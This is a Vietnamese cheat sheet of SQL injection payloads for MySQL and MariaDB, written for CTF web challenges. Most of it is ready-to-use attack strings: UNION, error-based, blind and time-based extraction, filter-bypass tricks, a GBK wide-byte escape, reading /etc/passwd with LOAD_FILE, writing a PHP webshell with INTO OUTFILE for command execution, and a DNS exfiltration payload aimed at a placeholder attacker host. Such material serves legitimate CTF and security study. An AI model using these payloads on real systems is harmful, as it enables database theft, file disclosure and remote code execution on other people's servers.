# MySQL và MariaDB

MySQL và MariaDB (bản tách nhánh của MySQL) là cặp hay gặp nhất trong CTF Web, nhất là ở bài PHP. Cú pháp gần như giống nhau, khác biệt nhỏ sẽ được ghi chú riêng.

> **Đã chạy thử** trên MariaDB 10.11 cho mọi payload trong trang, trừ những chỗ ghi rõ "chưa thử" hoặc "chỉ MySQL".

## Mục lục

- [Thông tin chung](#thông-tin-chung)
- [Liệt kê cơ sở dữ liệu, bảng, cột](#liệt-kê-cơ-sở-dữ-liệu-bảng-cột)
- [UNION mẫu](#union-mẫu)
- [Không có information_schema](#không-có-information_schema)
- [Error-based](#error-based)
- [Blind](#blind)
- [Stacked queries](#stacked-queries)
- [Đọc và ghi tệp](#đọc-và-ghi-tệp)
- [Chạy lệnh](#chạy-lệnh)
- [Out-of-band](#out-of-band)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Bẫy hay gặp](#bẫy-hay-gặp)

## Thông tin chung

| Mục đích | Cú pháp |
|---|---|
| Comment | `-- -` (bắt buộc có dấu cách sau `--`), `#`, `/* ... */` |
| Phiên bản | `@@version`, `version()` |
| Người dùng hiện tại | `user()`, `current_user()` |
| Cơ sở dữ liệu hiện tại | `database()`, `schema()` |
| Nối chuỗi | `CONCAT('a','b')`, `CONCAT_WS(':','a','b')`, `'a' 'b'` (hai chuỗi đứng cạnh nhau) |
| Cắt chuỗi | `SUBSTRING(s,2,1)`, `SUBSTR(s,2,1)`, `MID(s,2,1)`, `LEFT(s,1)` |
| Mã ký tự | `ASCII('a')`, `ORD('a')` |
| Độ dài | `LENGTH(s)` |
| Chuỗi không cần nháy | `0x61646d696e`, `X'61646d696e'`, `CHAR(97,100,109,105,110)` (đều là `admin`) |
| Điều kiện | `IF(điều_kiện, a, b)`, `CASE WHEN điều_kiện THEN a ELSE b END` |
| Gộp nhiều dòng | `GROUP_CONCAT(cot SEPARATOR ',')` |

Cơ sở dữ liệu có sẵn: `information_schema`, `mysql`, `performance_schema`, `sys`.

## Liệt kê cơ sở dữ liệu, bảng, cột

```sql
SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata
SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()
SELECT GROUP_CONCAT(table_schema,0x3a,table_name) FROM information_schema.tables WHERE table_schema NOT IN ('information_schema','mysql','performance_schema','sys')
SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users' AND table_schema=database()
SELECT GROUP_CONCAT(grantee,0x3a,privilege_type) FROM information_schema.user_privileges
```

Nhớ giữ điều kiện `table_schema=database()` khi lấy cột: `performance_schema` cũng có bảng `users` với các cột `USER`, `CURRENT_CONNECTIONS`, `TOTAL_CONNECTIONS`, sẽ bị lẫn vào kết quả nếu bạn bỏ điều kiện này.

Lấy mọi bảng và cột của cơ sở dữ liệu hiện tại trong một lần:

```sql
SELECT GROUP_CONCAT(table_name,0x3a,column_name SEPARATOR 0x7c) FROM information_schema.columns WHERE table_schema=database()
```

## UNION mẫu

Câu gốc có 2 cột, giá trị nằm trong chuỗi:

```text
x' ORDER BY 3-- -                                        lỗi => có 2 cột
x' UNION SELECT NULL,NULL-- -
x' UNION SELECT database(),user()-- -
x' UNION SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR 0x2c),2 FROM users-- -
```

Giá trị kiểu số thì bỏ dấu nháy: `-1 UNION SELECT @@version,2`.

## Không có information_schema

Bộ lọc chặn chữ `information_schema`, hoặc người dùng không có quyền đọc:

**Lấy tên bảng** từ bảng thống kê của InnoDB:

```sql
SELECT GROUP_CONCAT(table_name) FROM mysql.innodb_table_stats WHERE database_name=database()
```

Trên MySQL 5.7 trở lên còn có các view trong schema `sys` (ví dụ `sys.schema_table_statistics`), nhưng chúng cần `performance_schema` được bật. Trên MariaDB đã thử, view này trả về rỗng.

**Lấy tên cột bằng lỗi trùng tên.** Nối bảng với chính nó, MySQL báo lỗi kèm tên cột đầu tiên bị trùng:

```text
x' UNION SELECT * FROM (SELECT * FROM users a JOIN users b)c-- -
    => Duplicate column name 'id'
x' UNION SELECT * FROM (SELECT * FROM users a JOIN users b USING(id))c-- -
    => Duplicate column name 'username'
x' UNION SELECT * FROM (SELECT * FROM users a JOIN users b USING(id,username))c-- -
    => cột tiếp theo...
```

**Lấy dữ liệu khi không biết tên cột.** Tạo một bảng dẫn xuất mà tên cột là số, rồi chọn theo số:

```text
x' UNION SELECT `2`,`3` FROM (SELECT 1,2,3 UNION SELECT * FROM users)t-- -
```

Số lượng số trong `SELECT 1,2,3` phải đúng bằng số cột của bảng `users`.

## Error-based

```text
x' AND extractvalue(1,concat(0x7e,(SELECT flag FROM flags)))-- -
x' AND updatexml(1,concat(0x7e,(SELECT flag FROM flags)),1)-- -
```

Lỗi trả về: `XPATH syntax error: '~FLAG{...}'`. Dấu `~` (`0x7e`) được thêm vào đầu để chuỗi chắc chắn là đường dẫn XPath không hợp lệ.

Thông báo lỗi chỉ hiện khoảng 30 ký tự (MySQL 32). Lấy từng đoạn:

```text
x' AND extractvalue(1,concat(0x7e,(SELECT SUBSTRING(flag,1,30) FROM flags)))-- -
x' AND extractvalue(1,concat(0x7e,(SELECT SUBSTRING(flag,31,30) FROM flags)))-- -
```

Một cách cổ điển khác, dùng được khi `extractvalue` và `updatexml` bị chặn, dựa vào lỗi trùng khoá khi `GROUP BY` với `RAND()`:

```text
x' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT flag FROM flags),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
    => Duplicate entry 'FLAG{...}:1' for key 'group_key'
```

## Blind

**Kiểu đúng/sai:**

```text
Ao thun' AND ASCII(SUBSTRING((SELECT flag FROM flags),1,1))>69-- -
Ao thun' AND (SELECT flag FROM flags) LIKE 'FLAG%'-- -            không phân biệt hoa thường
Ao thun' AND (SELECT flag FROM flags) LIKE BINARY 'FLAG%'-- -     có phân biệt hoa thường
Ao thun' AND (SELECT flag FROM flags) REGEXP '^FLAG'-- -
```

**Lỗi có điều kiện** (khi phản hồi chỉ khác nhau lúc có lỗi):

```text
Ao thun' AND IF(1=1,(SELECT table_name FROM information_schema.tables),1)-- -     lỗi "Subquery returns more than 1 row"
Ao thun' AND IF(1=1,exp(710),1)-- -                                               lỗi "DOUBLE value is out of range"
```

**Thời gian:**

```text
x' AND (SELECT 1 FROM (SELECT IF(1=1,SLEEP(2),0))a)-- -
```

Bọc `SLEEP` trong bảng dẫn xuất `(SELECT ...)a` để nó **chạy đúng một lần**, không phụ thuộc số dòng của bảng. Kiểm thử cho thấy:

- `x' AND SLEEP(2)-- -` trả về ngay nếu không dòng nào khớp `name='x'`, vì MySQL không cần tính vế sau.
- `x' OR SLEEP(2)-- -` chạy `SLEEP` cho **từng dòng**, bảng có nhiều dòng sẽ treo rất lâu. Đừng dùng kiểu này.

## Stacked queries

Phụ thuộc thư viện kết nối. `mysqli_multi_query` của PHP cho phép, còn đa số thư viện khác (mysqli thường, PyMySQL mặc định, mysql2 của Node.js mặc định) không cho. Thử nhanh:

```text
x'; SELECT SLEEP(2)-- -
```

Không chờ mà còn báo lỗi cú pháp thì nghĩa là không có stacked queries.

## Đọc và ghi tệp

Kiểm tra quyền trước:

```sql
SELECT @@secure_file_priv
```

| Giá trị | Ý nghĩa |
|---|---|
| Rỗng | Không giới hạn thư mục |
| Một đường dẫn (ví dụ `/var/lib/mysql-files/`) | Chỉ đọc ghi trong thư mục đó. Đây là mặc định của image Docker MySQL 8 |
| `NULL` | MySQL: cấm hoàn toàn. MariaDB: không giới hạn (đã thử trên image Docker MariaDB) |

Ngoài ra người dùng cơ sở dữ liệu phải có quyền `FILE`.

**Đọc tệp:**

```text
x' UNION SELECT LOAD_FILE('/etc/passwd'),2-- -
```

`LOAD_FILE` trả về `NULL` (không báo lỗi) khi không đọc được, nên `NULL` có thể là do sai đường dẫn, thiếu quyền, hoặc tệp quá lớn.

**Ghi tệp:**

```text
x' UNION SELECT '<?php system($_GET[0]); ?>',2 INTO OUTFILE '/var/www/html/s.php'-- -
```

- Tệp đích **không được tồn tại sẵn**, MySQL không ghi đè.
- `INTO OUTFILE` ghi mọi cột, cách nhau bằng tab. `INTO DUMPFILE` ghi đúng một giá trị dạng nhị phân, hợp để ghi tệp nhị phân.
- Tệp được tạo bởi user chạy MySQL, nên thư mục web phải cho user đó ghi, và máy chủ web phải đọc được tệp.

## Chạy lệnh

MySQL không có hàm chạy lệnh có sẵn. Hai đường thường gặp trong CTF:

1. Ghi webshell vào thư mục web bằng `INTO OUTFILE` (ở trên), rồi gọi `/s.php?0=id`.
2. Ghi thư viện hàm do người dùng định nghĩa (UDF) vào thư mục plugin rồi tạo hàm. Đường này cần nhiều quyền và hiếm gặp trong bài Web.

## Out-of-band

Chỉ chạy khi máy chủ cơ sở dữ liệu là **Windows**, vì dựa vào đường dẫn mạng UNC (chưa thử):

```text
x' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX(flag) FROM flags),'.ATTACKER\\a')),2-- -
```

Tên miền chứa dữ liệu (đã mã hoá hex) sẽ được tra DNS, bạn đọc được ở máy chủ DNS của mình.

## Vượt bộ lọc

| Bị chặn | Thay bằng |
|---|---|
| Dấu cách | `/**/`, `%09`, `%0a`, `%0b`, `%0c`, `%0d`, dấu ngoặc: `x'UNION(SELECT(database()),(user()))#` |
| Dấu nháy | `0x61646d696e`, `CHAR(97,100,109,105,110)` |
| Dấu phẩy | `UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b`, `SUBSTRING(s FROM 1 FOR 1)`, `LIMIT 1 OFFSET 0` |
| Dấu bằng | `LIKE`, `REGEXP`, `BETWEEN 70 AND 70`, `IN (70)` |
| `OR`, `AND` | `\|\|`, `&&` |
| `UNION`, `SELECT` | `UnIoN`, `/*!50000UNION*/` (comment có phiên bản, MySQL vẫn chạy phần bên trong), `UNIUNIONON` nếu bộ lọc xoá một lượt |
| Dấu cách sau số | `1e0UNION SELECT 1,2` |
| `NULL` | `\N` |
| `information_schema` | Xem [Không có information_schema](#không-có-information_schema) |
| Comment | Tự đóng nháy: `x' OR '1'='1` |

**Wide byte (bảng mã GBK):** ứng dụng PHP cũ dùng `addslashes()` để thêm `\` trước dấu nháy, trong khi kết nối cơ sở dữ liệu dùng bảng mã GBK. Gửi `%bf%27`: `addslashes` biến thành `%bf%5c%27`, nhưng GBK hiểu `%bf%5c` là **một ký tự**, dấu nháy `%27` được giải phóng. Hiếm gặp nhưng là bài kinh điển (chưa thử).

## Bẫy hay gặp

- `--` phải có dấu cách theo sau. Dùng `-- -` hoặc `#` (mã hoá `%23` khi gửi trong URL).
- `||` là phép **OR** trong MySQL (trừ khi bật chế độ `PIPES_AS_CONCAT`), không phải nối chuỗi như PostgreSQL.
- `LIKE` không phân biệt hoa thường với collation thông dụng. So sánh chuỗi cũng vậy: `'admin'='ADMIN'` là đúng, và với collation kiểu `PAD SPACE`, `'admin'='admin   '` cũng đúng.
- `GROUP_CONCAT` bị cắt ở 1024 ký tự với MySQL mặc định (MariaDB mới là 1 MB). Dữ liệu dài thì lấy từng phần bằng `LIMIT` hoặc `SUBSTRING`.
- Truy vấn con đọc chính bảng đang `INSERT` hay `UPDATE`: MySQL báo lỗi 1093. Bọc qua bảng dẫn xuất `(SELECT ... FROM (SELECT * FROM users)t ...)`. MariaDB bản mới cho phép trực tiếp.
- `AND SLEEP()` không chạy nếu vế trước sai, `OR SLEEP()` chạy theo từng dòng (xem mục [Blind](#blind)).
